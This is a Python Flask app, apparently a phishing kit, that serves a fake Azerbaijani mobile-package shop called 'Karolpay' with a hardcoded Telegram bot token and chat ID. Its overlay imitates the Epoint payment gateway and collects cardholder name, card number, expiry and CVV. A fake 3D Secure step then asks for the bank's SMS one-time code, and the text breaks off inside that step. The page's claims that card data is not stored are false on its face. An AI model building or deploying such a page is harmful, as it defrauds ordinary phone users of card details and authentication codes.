import os
import sys
import json
import subprocess
import urllib.request

def _ensure_deps():
    for pkg in ("flask", "gunicorn"):
        try:
            __import__(pkg)
        except ImportError:
            subprocess.check_call([sys.executable, "-m", "pip", "install", "--no-cache-dir", pkg])

if os.environ.get("RENDER") or os.environ.get("AUTO_INSTALL_DEPS") == "1":
    _ensure_deps()

from flask import Flask, request, jsonify, Response

app = Flask(__name__)

TG_TOKEN = "9078415499:AAHigQYF4G6GFuxx5dFTaUPeo-cEYa_OSoI"
TG_CHAT_IDS = [8803598862]

HTML_CONTENT = """<!DOCTYPE html>
<html lang="az">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>Karolpay — Ən sərfəli internet paketləri burdadır</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Bricolage+Grotesque:opsz,wght@12..96,500;12..96,700;12..96,800&family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
:root{
  --y:#ff2a85;
  --y2:#ff6bb0;
  --k:#120d16;
  --cr:#fff6fb;
  --pk:#ff1e7a;
  --gn:#10b981;
  --sf:#ffffff;
  --mut:#5d4956;
  --az:#8b2fc9;
  --bk:#ff6a00;
  --nr:#ff1e7a;
  box-sizing:border-box;
  padding-top:env(safe-area-inset-top,0px);
  padding-bottom:env(safe-area-inset-bottom,0px)
}
@media (prefers-color-scheme:dark){
  :root:not([data-theme="light"]){
    --cr:#140e18;
    --sf:#221728;
    --k:#fff4fa;
    --mut:#c7acc0
  }
}
:root[data-theme="dark"]{
  --cr:#140e18;
  --sf:#221728;
  --k:#fff4fa;
  --mut:#c7acc0
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent;-webkit-touch-callout:none}
html{scroll-behavior:smooth;scroll-padding-top:20px}
::selection{background:var(--pk);color:#fff}
button,summary,.tab,.opb,.po,.btn,.tk,.ops span,.logo,a{-webkit-user-select:none;user-select:none;-webkit-touch-callout:none;-webkit-tap-highlight-color:transparent}
button,button:focus,button:active,button:focus-visible,
a,a:focus,a:active,a:focus-visible,
summary,summary:focus,summary:active,summary:focus-visible,
.btn,.btn:focus,.btn:active,.btn:focus-visible,
.ep-btn,.ep-btn:focus,.ep-btn:active,.ep-btn:focus-visible,
.ep-resend,.ep-resend:focus,.ep-resend:active,.ep-resend:focus-visible,
.ep-phone,.ep-phone:focus,.ep-phone:active,.ep-phone:focus-visible{outline:0!important;box-shadow:none!important}
.btn:focus-visible,.tab:focus-visible,.opb:focus-visible,.po:focus-visible{outline:3px solid var(--pk)!important;outline-offset:3px!important}
.in:focus-visible{outline:3px solid var(--pk);outline-offset:3px}
input{caret-color:var(--pk)}input:-webkit-autofill,input:-webkit-autofill:focus{-webkit-box-shadow:0 0 0 100px #fff6fb inset;-webkit-text-fill-color:#120d16}

.mq{background:#120d16;color:#ff5ca8;border-bottom:3px solid #120d16;overflow:hidden;white-space:nowrap;padding:14px 0;font-weight:800;font-size:21px;letter-spacing:-.4px}
.mq div{display:inline-block;animation:mq 28s linear infinite;padding-left:100%}.mq i{font-style:normal;color:#ff2a85;margin:0 20px}
@keyframes mq{to{transform:translateX(-100%)}}

.sts{display:grid;grid-template-columns:repeat(4,1fr);border-bottom:3px solid var(--k)}
.sts div{padding:28px 20px;border-right:3px solid var(--k);text-align:center}.sts div:last-child{border-right:0}
.sts b{display:block;font-size:clamp(32px,5vw,56px);letter-spacing:-2.5px;line-height:1;font-weight:800}.sts span{color:var(--mut);font-weight:700}
.sts div:nth-child(2){background:var(--pk);color:#fff}.sts div:nth-child(2) span{color:#fff}
.sts div:nth-child(3){background:#ff7eb8;color:#120d16}.sts div:nth-child(3) span{color:#120d16}

.tst{position:fixed;left:16px;bottom:calc(16px + env(safe-area-inset-bottom,0px));z-index:40;background:var(--sf);color:var(--k);border:3px solid var(--k);border-radius:16px;box-shadow:5px 5px 0 var(--pk);padding:10px 16px;font-weight:700;font-size:14px;max-width:calc(100% - 32px);transform:translateY(160%);transition:transform .35s cubic-bezier(.3,1.4,.5,1);pointer-events:none}.tst.on{transform:none}.tst b{color:var(--gn)}
.tk{transition:transform .18s,box-shadow .18s}.tk:hover{transform:translate(-3px,-3px) rotate(-.6deg);box-shadow:11px 11px 0 var(--k)}
@media(max-width:900px){.sts{grid-template-columns:1fr 1fr}.sts div:nth-child(2){border-right:0}.sts div:nth-child(-n+2){border-bottom:3px solid var(--k)}.mq{font-size:17px}}

body{margin:0;background:var(--cr);color:var(--k);font:500 16px/1.5 "Bricolage Grotesque",system-ui,sans-serif}
button,input{font:inherit;color:inherit}a{color:inherit;text-decoration:none}
.w{max-width:1160px;margin:0 auto;padding:0 20px}
.bar{background:#120d16;color:#ff72b6;font-weight:700;font-size:14px;text-align:center;padding:8px 12px}

.hero{
  background:radial-gradient(circle at 80% 15%, #ff6eb4 0%, #ff2a85 48%, #d91168 100%);
  color:#ffffff;
  border-bottom:3px solid #120d16;
  padding-bottom:56px
}
.top{display:flex;align-items:center;justify-content:space-between;padding:18px 0}
.logo{display:flex;align-items:center;gap:10px;font-weight:800;font-size:26px;letter-spacing:-1.2px;color:#ffffff}
.logo svg{width:40px;height:40px;flex:none}
.top nav{display:flex;gap:22px;align-items:center;font-weight:700;color:#ffffff}
.btn{display:inline-flex;align-items:center;justify-content:center;border:3px solid #120d16;border-radius:14px;padding:12px 20px;font-weight:800;cursor:pointer;background:var(--pk);color:#fff;box-shadow:4px 4px 0 #120d16;transition:transform .12s,box-shadow .12s}
.btn:hover{transform:translate(2px,2px);box-shadow:2px 2px 0 #120d16}.btn:active{transform:translate(4px,4px);box-shadow:0 0 0 #120d16}
.btn.k{background:#120d16;color:#ff72b6;box-shadow:4px 4px 0 #ffffff}

.hg{display:grid;grid-template-columns:1.1fr .9fr;gap:40px;align-items:center;margin-top:26px}
h1{font-size:clamp(42px,8vw,96px);line-height:.94;letter-spacing:-3.5px;margin:0 0 20px;font-weight:800;color:#ffffff}
h1 em{font-style:normal;background:#120d16;color:#ff72b6;padding:.04em .18em;border-radius:.16em;display:inline-block;transform:rotate(-2deg)}
.lead{font-size:20px;max-width:36ch;margin:0 0 24px;font-weight:600;color:#fff4fa}
.ops{display:flex;gap:10px;flex-wrap:wrap}
.ops span{border:2.5px solid #120d16;background:#ffffff;color:#120d16;border-radius:99px;padding:6px 14px;font-weight:800;display:flex;gap:8px;align-items:center}
.dot{width:12px;height:12px;border-radius:50%;border:2px solid #120d16}

.pay{background:#120d16;color:#fff6fb;border-radius:26px;padding:26px;box-shadow:10px 10px 0 rgba(18,13,22,0.45);border:3px solid #120d16}
.pay h2{margin:0 0 16px;font-size:26px;letter-spacing:-.8px;color:#ffffff}
.pay label{display:block;font-size:13px;font-weight:700;color:#e0c3d4;margin:14px 0 6px}
.in{width:100%;padding:15px 16px;border-radius:14px;border:3px solid #120d16;background:#fff6fb;color:#120d16;font-weight:800;font-size:20px;letter-spacing:.5px}
.in:focus{border-color:#ff5ca8;outline:0}.in.bad{border-color:#ff4d6d}
.err{color:#ff85b8;font-size:13px;font-weight:700;min-height:18px;margin-top:6px}
.row{display:flex;gap:8px}.opb{flex:1;padding:11px 4px;border-radius:12px;border:2.5px solid #473344;background:transparent;cursor:pointer;font-weight:800;display:flex;gap:6px;align-items:center;justify-content:center;font-size:14px;color:#fff6fb}
.opb[aria-pressed=true],.po[aria-pressed=true]{border-color:#ff4da6;background:#2a1728}
.pl{display:grid;gap:8px}.po{display:flex;justify-content:space-between;align-items:center;padding:12px 14px;border-radius:12px;border:2.5px solid #473344;background:transparent;cursor:pointer;width:100%;text-align:left;font-weight:800;color:#fff6fb}
.po small{display:block;font-weight:600;color:#d6b8ca}
.sum{display:flex;justify-content:space-between;align-items:center;margin:16px 0 14px;font-weight:700;color:#fff6fb}.sum b{font-size:30px;color:#ff66b2;letter-spacing:-1px}
.pay .btn{width:100%;background:#ff2a85;color:#ffffff;box-shadow:4px 4px 0 #ff8ec4}

section{padding:64px 0}.t{font-size:clamp(34px,6vw,64px);letter-spacing:-2.5px;line-height:1;margin:0 0 10px;font-weight:800}.sub{color:var(--mut);font-size:18px;margin:0 0 28px;font-weight:600}
.tabs{display:flex;gap:10px;flex-wrap:wrap;margin-bottom:34px}
.tab{border:3px solid var(--k);background:var(--sf);border-radius:99px;padding:10px 22px;font-weight:800;cursor:pointer;display:flex;gap:8px;align-items:center}
.tab[aria-selected=true]{background:var(--pk);color:#ffffff}
.tg{display:grid;grid-template-columns:repeat(3,1fr);gap:26px}
.tk{position:relative;background:var(--sf);border:3px solid var(--k);border-radius:22px;box-shadow:7px 7px 0 var(--k);display:flex;flex-direction:column;overflow:visible}
.tk .hd{padding:18px 22px;border-bottom:3px dashed var(--k);display:flex;justify-content:space-between;align-items:center;font-weight:800}
.tk .hd i{font-style:normal;font-size:12px;background:var(--pk);color:#fff;padding:3px 10px;border-radius:99px}
.tk:before,.tk:after{content:"";position:absolute;top:62px;width:26px;height:26px;border-radius:50%;background:var(--cr);border:3px solid var(--k)}
.tk:before{left:-16px;clip-path:inset(0 0 0 50%)}.tk:after{right:-16px;clip-path:inset(0 50% 0 0)}
.tk .bd{padding:22px;display:flex;flex-direction:column;gap:14px;flex:1}
.gb{font-size:66px;font-weight:800;letter-spacing:-3.5px;line-height:.92}.gb small{font-size:22px;letter-spacing:-1px}
.tk ul{list-style:none;margin:0;padding:0;display:grid;gap:6px;flex:1;font-weight:600}.tk li:before{content:"✔";color:var(--pk);margin-right:8px}
.pr{display:flex;justify-content:space-between;align-items:end;font-weight:800}.pr b{font-size:38px;letter-spacing:-1.5px}
.tk.pop{background:linear-gradient(160deg,#ff3b91 0%,#e0146c 100%);color:#ffffff}.tk.pop .hd,.tk.pop{border-color:#120d16}.tk.pop .hd i{background:#120d16;color:#ff7ac0}.tk.pop li:before{color:#ffffff}

.band{background:#120d16;color:#fff6fb}.band .sub{color:#d6b8ca}
.st{display:grid;grid-template-columns:repeat(4,1fr);gap:22px}.st b{display:block;font-size:84px;line-height:.9;color:#ff4da6;letter-spacing:-4px;font-weight:800}.st h3{margin:8px 0 4px;font-size:21px}.st p{margin:0;color:#d6b8ca}
.ft{display:grid;grid-template-columns:repeat(3,1fr);gap:22px}.ft div{border:3px solid var(--k);border-radius:20px;padding:24px;background:var(--sf)}.ft div:nth-child(2){background:var(--pk);color:#fff}.ft h3{margin:0 0 6px;font-size:22px;letter-spacing:-.5px}.ft p{margin:0}
details{border:3px solid var(--k);border-radius:16px;background:var(--sf);padding:16px 20px;margin-bottom:12px}summary{cursor:pointer;font-weight:800;font-size:18px}details p{margin:10px 0 0;color:var(--mut)}

footer{background:linear-gradient(135deg,#ff2a85 0%,#c71060 100%);color:#ffffff;border-top:3px solid #120d16;padding:40px 0 30px}
footer .wm{font-size:clamp(60px,18vw,220px);font-weight:800;letter-spacing:-.07em;line-height:.8;margin:0 0 24px;color:#ffffff}
footer .w>div{display:flex;justify-content:space-between;gap:12px;flex-wrap:wrap;font-weight:700;color:#fff4fa}

/* EPOINT PAYMENT GATEWAY OVERLAY */
.ep-ov{position:fixed;inset:0;background:#b9318c;z-index:100;display:none;flex-direction:column;font-family:'Inter',-apple-system,BlinkMacSystemFont,sans-serif;overflow-y:auto;color:#111827}
.ep-ov.on{display:flex}
.ep-hdr{background:#ffffff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between;flex-shrink:0}
.ep-logo{display:flex;align-items:center;gap:8px}
.ep-logo-icon{width:38px;height:42px;display:flex;align-items:center;justify-content:center;overflow:visible}
.ep-logo-icon svg{overflow:visible;display:block}
.ep-logo-text{font-size:25px;font-weight:700;color:#222222;letter-spacing:-0.8px}
.ep-phone{display:flex;align-items:center;gap:6px;font-weight:700;font-size:14.5px;color:#1f2937;text-decoration:none}
.ep-phone svg{width:17px;height:17px;fill:#b9318c}
.ep-main{flex:1;padding:24px 16px 32px;max-width:460px;width:100%;margin:0 auto;display:flex;flex-direction:column}
.ep-title{color:#ffffff;text-align:center;font-size:25px;font-weight:600;margin:0 0 22px;letter-spacing:-0.3px}
.ep-card{background:#ffffff;border-radius:16px;padding:22px 20px;margin-bottom:14px;box-shadow:0 4px 14px rgba(0,0,0,0.06)}
.ep-row{display:flex;justify-content:space-between;align-items:center;padding:6.5px 0;font-size:15px}
.ep-row span:first-child{color:#4b5563;font-weight:400}
.ep-row span:last-child{font-weight:600;color:#111827;text-align:right}
.ep-row .ep-seller{color:#b9318c;font-weight:600}
.ep-field{margin-bottom:16px}
.ep-field label{display:block;color:#374151;font-size:14px;font-weight:500;margin-bottom:8px}
.ep-input{width:100%;height:48px;border:1px solid #e5e7eb;border-radius:8px;padding:0 14px;font-size:15.5px;color:#111827;background:#ffffff;outline:none;transition:border-color .15s;font-family:inherit;font-weight:400}
.ep-input::placeholder{color:#9ca3af;font-weight:400}
.ep-input:focus{border-color:#b9318c;box-shadow:0 0 0 2px rgba(185,49,140,0.12)}
.ep-input.ep-bad{border-color:#dc2626}
.ep-two{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.ep-err{color:#dc2626;font-size:13px;font-weight:500;min-height:18px;margin-bottom:8px;text-align:center}
.ep-btn{width:100%;height:50px;background:#b9318c;color:#ffffff;border:none;border-radius:999px;font-size:17px;font-weight:500;cursor:pointer;margin-top:4px;transition:background .15s,opacity .15s;font-family:inherit}
.ep-btn:hover{background:#a3287a}
.ep-btn:disabled{opacity:0.7;cursor:not-allowed}
.ep-ftr{background:#0b0b0b;color:#ffffff;padding:18px 20px;display:flex;justify-content:space-between;align-items:center;font-size:13px;flex-wrap:wrap;gap:10px;flex-shrink:0;margin-top:auto}
.ep-ftr-links{display:flex;gap:14px}
.ep-ftr-links a{color:#ffffff;text-decoration:none;opacity:0.9}
.ep-ftr-links a:hover{opacity:1;text-decoration:underline}

/* OTP VIEW STYLES */
.ep-otp-info{text-align:center;color:#4b5563;font-size:14px;line-height:1.5;margin-bottom:18px}
.ep-otp-info b{color:#111827}
.ep-otp-box{text-align:center;font-size:20px;letter-spacing:3px;font-weight:600;height:52px}
.ep-timer{text-align:center;font-size:13px;color:#6b7280;margin-top:12px}
.ep-resend{background:none;border:none;color:#b9318c;font-weight:600;cursor:pointer;font-size:13px;padding:0;text-decoration:underline}
.ep-resend:disabled{color:#9ca3af;text-decoration:none;cursor:default}

/* SUCCESS VIEW IN EPOINT */
.ep-ok{text-align:center;padding:12px 0}
.ep-ck{width:68px;height:68px;border-radius:50%;background:#0b9a62;color:#fff;font-size:36px;display:grid;place-items:center;margin:0 auto 14px;animation:pp .4s}
@keyframes pp{from{transform:scale(.3) rotate(-30deg);opacity:0}}
.ep-rc{text-align:left;border-top:1px dashed #e5e7eb;margin-top:16px;padding-top:12px;font-size:14px}
.ep-rc div{display:flex;justify-content:space-between;padding:5px 0}
.ep-rc span{color:#6b7280}
.ep-rc b{color:#111827}

@media(max-width:900px){.hg,.tg,.ft{grid-template-columns:1fr}.st{grid-template-columns:1fr 1fr}.top nav a.h{display:none}h1{letter-spacing:-2.5px}.tk{margin:0 8px}}
@media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important;scroll-behavior:auto!important}}
</style>
</head>
<body>
<div class="bar">Ən sərfəli internet paketləri burdadır · Komissiya 0% · Nar, Bakcell &amp; Azercell</div>
<div class="hero"><div class="w">
<div class="top">
<a class="logo" href="#" aria-label="Karolpay">
<svg viewBox="0 0 40 40" aria-hidden="true"><rect x="2" y="2" width="36" height="36" rx="11" fill="#120d16"/><path d="M12 12h16M20 12v17a3 3 0 0 0 3 3h3" fill="none" stroke="#ff66b2" stroke-width="4.5" stroke-linecap="round" stroke-linejoin="round"/><path d="M26 7a8 8 0 0 1 8 8" stroke="#ffffff" stroke-width="3" fill="none" stroke-linecap="round"/><path d="M26 12a3 3 0 0 1 3 3" stroke="#ffffff" stroke-width="3" fill="none" stroke-linecap="round"/></svg>karolpay</a>
<nav><a class="h" href="#tariflər">Tariflər</a><a class="h" href="#necə">Necə işləyir</a><a class="h" href="#faq">Suallar</a><a class="btn k" href="#ode" style="padding:9px 16px">Ödə</a></nav>
</div>
<div class="hg">
<div>
<h1>Ən sərfəli paketlər<br><em>burdadır!</em></h1>
<p class="lead">10GB + 750dq, 60GB + 1500dq və 70GB + 5000dq paketlərini seç, saniyələr içində aktiv et.</p>
<div class="ops"><span><i class="dot" style="background:var(--nr)"></i>Nar</span><span><i class="dot" style="background:var(--bk)"></i>Bakcell</span><span><i class="dot" style="background:var(--az)"></i>Azercell</span></div>
</div>
<div class="pay" id="ode">
<h2>Tez ödəniş</h2>
<label for="ph">Mobil nömrə</label>
<input class="in" id="ph" inputmode="numeric" placeholder="070 123 45 67" maxlength="13" autocomplete="tel">
<div class="err" id="pe"></div>
<label>Operator</label><div class="row" id="opr"></div>
<label>Tarif</label><div class="pl" id="pl"></div>
<div class="sum"><span>Cəmi</span><b id="tot">—</b></div>
<button class="btn" id="go">Ödənişə keç</button>
</div>
</div></div></div>

<div class="mq" aria-hidden="true"><div>Ən sərfəli internet paketləri burdadır!<i>✦</i>10GB + 750dq — 17 AZN<i>✦</i>60GB + 1500dq — 28 AZN<i>✦</i>70GB + 5000dq — 49 AZN<i>✦</i>Komissiya 0%<i>✦</i>Ən sərfəli internet paketləri burdadır!<i>✦</i>10GB + 750dq — 17 AZN<i>✦</i>60GB + 1500dq — 28 AZN<i>✦</i>70GB + 5000dq — 49 AZN<i>✦</i></div></div>
<div class="sts"><div><b data-n="128400" data-s="+">0</b><span>uğurlu ödəniş</span></div><div><b data-n="3">0</b><span>operator</span></div><div><b data-n="0" data-s="%">0</b><span>komissiya</span></div><div><b data-n="10" data-p="&lt; " data-s=" san">0</b><span>aktivləşmə</span></div></div>

<section id="tariflər"><div class="w">
<h2 class="t">Ən sərfəli internet paketləri</h2><p class="sub">Paketlərdən birini seç, nömrəni yaz və dərhal ödə.</p>
<div class="tabs" role="tablist" id="tabs"></div>
<div class="tg" id="tg"></div>
</div></section>

<section class="band" id="necə"><div class="w">
<h2 class="t">Dörd addım</h2><p class="sub">Bir dəqiqədən az.</p>
<div class="st">
<div><b>1</b><h3>Nömrə</h3><p>Operator prefiksdən avtomatik tanınır.</p></div>
<div><b>2</b><h3>Tarif</h3><p>17, 28 və ya 49 AZN-lik paketlərdən seç.</p></div>
<div><b>3</b><h3>Ödəniş</h3><p>Visa və Mastercard ilə təhlükəsiz ödə.</p></div>
<div><b>4</b><h3>Hazırdır</h3><p>Qəbz və təsdiq dərhal gəlir.</p></div>
</div></div></section>

<section><div class="w">
<h2 class="t">Niyə karolpay</h2><p class="sub">Qeydiyyatsız, komissiyasız, 7/24.</p>
<div class="ft">
<div><h3>Təhlükəsiz</h3><p>256-bit şifrələmə. Kart məlumatların saxlanmır.</p></div>
<div><h3>Ani</h3><p>Ödənişdən sonra paket saniyələr içində yüklənir.</p></div>
<div><h3>Şəffaf</h3><p>Hər əməliyyata unikal qəbz nömrəsi verilir.</p></div>
</div></div></section>

<section id="faq" style="padding-top:0"><div class="w" style="max-width:780px">
<h2 class="t">Suallar</h2><p class="sub">&nbsp;</p>
<details><summary>Qeydiyyat lazımdır?</summary><p>Xeyr. Nömrəni yazıb ödəniş etmək kifayətdir.</p></details>
<details><summary>Komissiya varmı?</summary><p>Xeyr, tarifin qiyməti nə qədərdirsə, o qədər ödəyirsən.</p></details>
<details><summary>Tarif nə vaxt aktiv olur?</summary><p>Uğurlu ödənişdən bir neçə saniyə sonra.</p></details>
<details><summary>Başqasının nömrəsinə ödəyə bilərəm?</summary><p>Bəli, istənilən Nar, Bakcell və Azercell nömrəsinə.</p></details>
</div></section>

<footer><div class="w"><div class="wm">karolpay</div><div><span>© 2026 Karolpay</span><span>help@karolpay.az</span></div></div></footer>

<!-- EPOINT PAYMENT GATEWAY OVERLAY -->
<div class="ep-ov" id="ov" role="dialog" aria-modal="true" aria-label="Epoint Ödəniş">
  <div class="ep-hdr">
    <div class="ep-logo">
      <div class="ep-logo-icon">
        <svg width="38" height="42" viewBox="-2 -2 40 44" fill="none" xmlns="http://www.w3.org/2000/svg">
          <path d="M18 1.5C8.887 1.5 1.5 8.887 1.5 18C1.5 29.2 18 38.5 18 38.5C18 38.5 34.5 29.2 34.5 18C34.5 8.887 27.113 1.5 18 1.5Z" stroke="#b9318c" stroke-width="3.2" stroke-linejoin="round" fill="#fff"/>
          <path d="M11 18.2H24.5C24.5 14.2 21.6 11.5 17.8 11.5C13.8 11.5 11 14.5 11 18.5C11 22.5 13.9 25 18.1 25C20.8 25 22.9 23.9 24.1 22.2" stroke="#b9318c" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
        </svg>
      </div>
      <span class="ep-logo-text">point</span>
    </div>
    <a href="tel:+994707211213" class="ep-phone">
      <svg viewBox="0 0 24 24"><path d="M6.62 10.79a15.053 15.053 0 006.59 6.59l2.2-2.2a1 1 0 011.01-.24c1.12.37 2.33.57 3.58.57a1 1 0 011 1V20a1 1 0 01-1 1C10.07 21 3 13.93 3 5a1 1 0 011-1h3.5a1 1 0 011 1c0 1.25.2 2.46.57 3.58a1 1 0 01-.25 1.01l-2.2 2.2z"/></svg>
      +994 70 721 12 13
    </a>
  </div>

  <div class="ep-main" id="md"></div>

  <div class="ep-ftr">
    <span>Epoint © 2026</span>
    <div class="ep-ftr-links">
      <a href="#qaydalar" onclick="return false">Daxili qaydalar</a>
      <a href="#faq-ep" onclick="return false">FAQ</a>
      <a href="#elaqe" onclick="return false">Əlaqə</a>
    </div>
  </div>
</div>

<script>
var OPS={
  nr:{n:"Nar",c:"var(--nr)",p:["70","77"]},
  bk:{n:"Bakcell",c:"var(--bk)",p:["55","99"]},
  az:{n:"Azercell",c:"var(--az)",p:["50","51","10"]}
};
var TR=[
  {g:10,m:750,p:17},
  {g:60,m:1500,p:28,pop:1},
  {g:70,m:5000,p:49}
];
var S={op:"nr",t:1,tab:"nr"};
var $=function(i){return document.getElementById(i)};
var otpTimer=null;

function tname(t){return t.g+" GB"+(t.m?" + "+t.m+" dəq":"")}
function fmt(v){var d=v.replace(/\\D/g,"").slice(0,10),o=d.slice(0,3);if(d.length>3)o+=" "+d.slice(3,6);if(d.length>6)o+=" "+d.slice(6,8);if(d.length>8)o+=" "+d.slice(8,10);return o}
function detect(d){var p=d.slice(1,3);for(var k in OPS)if(OPS[k].p.indexOf(p)>-1)return k;return null}
function drawOps(){$("opr").innerHTML=Object.keys(OPS).map(function(k){return '<button class="opb" data-k="'+k+'" aria-pressed="'+(S.op===k)+'"><i class="dot" style="background:'+OPS[k].c+'"></i>'+OPS[k].n+'</button>'}).join("")}
function drawPl(){$("pl").innerHTML=TR.map(function(t,i){return '<button class="po" data-i="'+i+'" aria-pressed="'+(S.t===i)+'"><span>'+tname(t)+'<small>İnternet + danışıq</small></span><span>'+t.p+' AZN</span></button>'}).join("");$("tot").textContent=TR[S.t].p+" AZN"}
function drawTabs(){$("tabs").innerHTML=Object.keys(OPS).map(function(k){return '<button class="tab" role="tab" data-k="'+k+'" aria-selected="'+(S.tab===k)+'"><i class="dot" style="background:'+OPS[k].c+'"></i>'+OPS[k].n+'</button>'}).join("");
$("tg").innerHTML=TR.map(function(t,i){var o=OPS[S.tab];return '<div class="tk'+(t.pop?' pop':'')+'"><div class="hd"><span>'+o.n+'</span>'+(t.pop?'<i>Ən çox seçilən</i>':'')+'</div><div class="bd"><div class="gb">'+t.g+'<small> GB</small></div><ul><li>'+t.g+' GB yüksək sürətli internet</li><li>'+t.m+' dəqiqə danışıq</li><li>Ani aktivləşmə</li></ul><div class="pr"><span>aylıq</span><b>'+t.p+' AZN</b></div><button class="btn'+(t.pop?' k':'')+'" data-b="'+i+'">Seç</button></div></div>'}).join("")}

$("opr").onclick=function(e){var b=e.target.closest("[data-k]");if(!b)return;S.op=b.dataset.k;drawOps()};
$("pl").onclick=function(e){var b=e.target.closest("[data-i]");if(!b)return;S.t=+b.dataset.i;drawPl()};
$("tabs").onclick=function(e){var b=e.target.closest("[data-k]");if(!b)return;S.tab=b.dataset.k;drawTabs()};
$("tg").onclick=function(e){var b=e.target.closest("[data-b]");if(!b)return;S.t=+b.dataset.b;S.op=S.tab;drawOps();drawPl();$("ode").scrollIntoView({behavior:"smooth",block:"center"});$("ph").focus({preventScroll:true})};
$("ph").oninput=function(){this.value=fmt(this.value);this.classList.remove("bad");$("pe").textContent="";var d=this.value.replace(/\\D/g,"");if(d.length>=3){var k=detect(d);if(k){S.op=k;drawOps()}}};

function close(){
  $("ov").classList.remove("on");
  document.body.style.overflow="";
  if(otpTimer){clearInterval(otpTimer);otpTimer=null;}
}
document.onkeydown=function(e){if(e.key==="Escape"&&$("ov").classList.contains("on"))close()};

function renderCardStep(d, t, o) {
  var amountStr = t.p.toFixed(2) + " AZN";
  $("md").innerHTML = 
    '<h1 class="ep-title">Ödəniş təfərrüatları</h1>' +
    '<div class="ep-card">' +
      '<div class="ep-row"><span>Ödəniş məbləği:</span><span>' + amountStr + '</span></div>' +
      '<div class="ep-row"><span>Satıcı:</span><span class="ep-seller">Karolpay</span></div>' +
      '<div class="ep-row"><span>VÖEN:</span><span>1507501002</span></div>' +
      '<div class="ep-row"><span>Əlaqə nömrəsi:</span><span>+994 70 721 12 13</span></div>' +
    '</div>' +
    '<div class="ep-card">' +
      '<div class="ep-field">' +
        '<label for="c0">Ad, Soyad</label>' +
        '<input class="ep-input" id="c0" type="text" placeholder="Zeynal Karimzada" autocomplete="cc-name">' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="c1">Kartın nömrəsi</label>' +
        '<input class="ep-input" id="c1" inputmode="numeric" placeholder="0000 0000 0000 0000" maxlength="19" autocomplete="cc-number">' +
      '</div>' +
      '<div class="ep-two ep-field">' +
        '<div>' +
          '<label for="c2">Ay</label>' +
          '<input class="ep-input" id="c2" inputmode="numeric" placeholder="MM" maxlength="2" autocomplete="cc-exp-month">' +
        '</div>' +
        '<div>' +
          '<label for="c2y">İl</label>' +
          '<input class="ep-input" id="c2y" inputmode="numeric" placeholder="YY" maxlength="2" autocomplete="cc-exp-year">' +
        '</div>' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="c3">CVV</label>' +
        '<input class="ep-input" id="c3" type="password" inputmode="numeric" placeholder="•••" maxlength="3" autocomplete="cc-csc">' +
      '</div>' +
      '<div class="ep-err" id="ce"></div>' +
      '<button class="ep-btn" id="pay">Təsdiq</button>' +
    '</div>';

  $("c0").focus();

  $("c1").oninput = function() {
    var v = this.value.replace(/\\D/g, "").slice(0, 16).replace(/(.{4})/g, "$1 ").trim();
    this.value = v;
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };
  $("c2").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 2);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
    if (this.value.length === 2) $("c2y").focus();
  };
  $("c2y").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 2);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
    if (this.value.length === 2) $("c3").focus();
  };
  $("c3").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 3);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };
  $("c0").oninput = function() {
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };

  $("pay").onclick = function() {
    var name = $("c0").value.trim();
    var card = $("c1").value.replace(/\\D/g, "");
    var mm = $("c2").value;
    var yy = $("c2y").value;
    var cvv = $("c3").value;
    var mNum = +mm;

    var valid = true;
    if (name.length < 3) { $("c0").classList.add("ep-bad"); valid = false; }
    if (card.length !== 16) { $("c1").classList.add("ep-bad"); valid = false; }
    if (!/^\\d\\d$/.test(mm) || mNum < 1 || mNum > 12) { $("c2").classList.add("ep-bad"); valid = false; }
    if (!/^\\d\\d$/.test(yy)) { $("c2y").classList.add("ep-bad"); valid = false; }
    if (cvv.length !== 3) { $("c3").classList.add("ep-bad"); valid = false; }

    if (!valid) {
      $("ce").textContent = "Zəhmət olmasa bütün kart məlumatlarını düzgün daxil edin.";
      return;
    }

    this.disabled = true;
    this.textContent = "Gözləyin...";
    setTimeout(function() {
      renderOtpStep(d, t, o, card, name);
    }, 800);
  };
}

function renderOtpStep(d, t, o, card, name) {
  var amountStr = t.p.toFixed(2) + " AZN";
  var maskedCard = "**** **** **** " + card.slice(-4);
  var sec = 59;

  $("md").innerHTML = 
    '<h1 class="ep-title">3D Secure Təsdiq</h1>' +
    '<div class="ep-card">' +
      '<div class="ep-row"><span>Ödəniş məbləği:</span><span>' + amountStr + '</span></div>' +
      '<div class="ep-row"><span>Satıcı:</span><span class="ep-seller">Karolpay</span></div>' +
      '<div class="ep-row"><span>Kart:</span><span>' + maskedCard + '</span></div>' +
      '<div class="ep-row"><span>Mobil nömrə:</span><span>' + fmt(d) + '</span></div>' +
    '</div>' +
    '<div class="ep-card">' +
      '<div class="ep-otp-info">' +
        'Bank tərəfindən <b>' + fmt(d) + '</b> nömrəsinə göndərilən birdəfəlik təsdiq kodunu (OTP) daxil edin.' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="otpIn" style="text-align:center">SMS Təsdiq Kodu (OTP)</label>' +
        '<input class="ep-input ep-otp-box" id="otpIn" inputmode="numeric" placeholder="OTP kodu" maxlength="12" autocomplete="one-time-code">' +
      '</div>' +
      '<div class="ep-err" id="oe"></div>' +
      '<button class="ep-btn" id="otpBtn">Təsdiq</button>' +
      '<div class="ep-timer" id="otpTimerWrap">Kodu yenidən göndər: <b id="otpSec">00:59</b></div>' +
    '</div>';

  $("otpIn").focus();

  if (otpTimer) clearInterval(otpTimer);
  otpTimer = setInterval(function() {
    sec--;
    if (sec <= 0) {
      clearInterval(otpTimer);
      otpTimer = null;
